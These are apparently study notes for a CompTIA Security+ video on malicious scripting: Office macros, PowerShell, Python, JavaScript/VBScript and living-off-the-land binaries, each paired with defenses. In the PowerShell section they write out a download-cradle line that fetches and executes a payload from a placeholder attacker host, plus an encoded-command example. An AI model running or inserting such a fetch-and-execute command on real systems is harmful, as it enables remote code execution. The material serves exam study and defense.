# Malicious Code
**Professor Messer – CompTIA Security+ SY0-701 – Objective 2.4**

## Overview
Malicious code refers to scripts, macros, and executable content embedded in documents and web pages that executes without user awareness and causes harm. This video focuses specifically on scripting-based malicious code — PowerShell attacks, Python scripts, macros, and other interpreted code used in modern attacks.

## Key Topics Covered

### What Is Malicious Code (in This Context)?
- Executable code designed to perform unauthorized or harmful actions.
- In this video, Professor Messer focuses on **scripting and interpreted code** rather than compiled malware:
  - Macros (VBA in Office documents)
  - PowerShell scripts
  - Python scripts
  - JavaScript
  - Bash/shell scripts
- These are particularly dangerous because:
  - They use legitimate, trusted tools and interpreters.
  - They often bypass traditional AV scanning.
  - They are flexible and powerful.

### Macro-Based Attacks

#### What Are Macros?
- **Macros** are embedded scripts (VBA — Visual Basic for Applications) in Microsoft Office documents (Word, Excel, PowerPoint, Access).
- Legitimate use: Automate repetitive tasks (format reports, process data).
- Malicious use: Execute malware, download payloads, create persistence.

#### Macro-Based Attack Flow
1. Attacker creates a malicious Office document with embedded macros.
2. Document is delivered via phishing email or malicious download.
3. Victim opens the document; prompted to "Enable Content" (enable macros).
4. Social engineering convinces the victim to enable macros ("You must enable macros to view this invoice").
5. Macro executes: downloads and runs malware, creates a backdoor, steals credentials.

#### Macro Defense
- **Disable macros by default** — Microsoft Office now blocks macros in documents from the internet by default (Mark of the Web).
- **Group Policy** — Enforce macro restrictions across the organization.
- **Signed macros only** — Only allow macros signed by a trusted publisher.
- **Email filtering** — Block Office documents with macros from untrusted senders.
- **User training** — Never enable macros from an unknown or unexpected document.

### PowerShell-Based Attacks

#### Why PowerShell?
- PowerShell is a powerful scripting language and shell built into Windows.
- Administrators use it for legitimate system management.
- Attackers use it because:
  - It's trusted by the OS.
  - It can access system APIs, WMI, Active Directory, network resources.
  - Scripts can be executed entirely in memory (fileless).
  - Execution policy can often be bypassed.

#### PowerShell Attack Techniques
- **Encoded commands:** Attackers base64-encode PowerShell commands to evade string-based detection.
  ```powershell
  powershell.exe -EncodedCommand SQBFAFgA...
  ```
- **Download Cradle:** PowerShell downloads and immediately executes a payload from the internet without writing to disk.
  ```powershell
  IEX (New-Object Net.WebClient).DownloadString('http://evil.com/payload.ps1')
  ```
- **Reflective loading:** Load malicious assemblies directly into memory.
- **Bypass execution policy:** `-ExecutionPolicy Bypass` allows unsigned scripts.

#### PowerShell Defense
- **PowerShell Constrained Language Mode** — Restricts what PowerShell can do; limits attacker capabilities.
- **Script Block Logging** — Logs all PowerShell script content executed; even obfuscated commands are logged after deobfuscation.
- **Module Logging** — Logs which PowerShell modules are imported.
- **Transcription Logging** — Records all PowerShell input/output to a log file.
- **AMSI (Antimalware Scan Interface)** — Allows AV tools to inspect PowerShell scripts in memory before execution.
- **Application whitelisting** — Only allow signed PowerShell scripts.

### Python-Based Attacks
- Python scripts can be used for:
  - Port scanning and reconnaissance.
  - Exploit development and delivery.
  - Data exfiltration.
  - Creating network tools (reverse shells, C2 clients).
- Attackers may compile Python scripts to executables (PyInstaller) to evade detection.
- **Defense:** Application whitelisting, behavioral monitoring, script logging.

### JavaScript/VBScript Malicious Code
- **JavaScript:** Used in browsers and increasingly on the desktop (Node.js, Windows Script Host).
  - Drive-by downloads.
  - Browser-based cryptominers.
  - Malicious redirects.
- **VBScript (Windows Script Host):** Legacy scripting in Windows.
  - Many malicious script droppers use `.vbs`, `.js`, `.wsf`, `.hta` file extensions.
  - **Defense:** Disable Windows Script Host where not needed; file extension blocking.

### Living-Off-the-Land (LotL) Attacks
- Attackers use legitimate OS tools and interpreters for malicious purposes.
- **LOLBins (Living-off-the-Land Binaries):** Legitimate Windows binaries abused for malicious purposes.
  - `mshta.exe` – Executes HTA files; used to bypass application controls.
  - `regsvr32.exe` – Registers DLLs; can be used to execute remote scripts.
  - `certutil.exe` – Certificate tool; can be used to download files.
  - `wmic.exe` – Windows Management Instrumentation; command execution.
  - `rundll32.exe` – Runs DLLs; used to execute malicious DLLs.
- **Why effective:** These tools are signed by Microsoft and trusted; AV/whitelisting often can't block them.
- **Defense:** Behavioral monitoring; alerting on unusual uses of these tools; EDR.

### Malicious Scripts in General
- Any scripting language can be weaponized.
- The key defenses are:
  1. **Restrict script execution** where possible.
  2. **Log all script execution** and monitor logs.
  3. **Behavioral detection** — look for suspicious actions (network connections, memory injection) regardless of what tool is doing them.
  4. **Email filtering** — Block script file attachments.
  5. **EDR** — Detect malicious script behavior even when using trusted interpreters.

## Why This Topic Matters
Malicious code through scripting is a major vector in modern attacks (especially fileless malware and living-off-the-land techniques). Security+ tests knowledge of macro-based attacks (enable content social engineering), PowerShell attack techniques, and the key defenses (PowerShell logging, AMSI, constrained language mode). Understand that these attacks are dangerous precisely because they use trusted, legitimate tools.
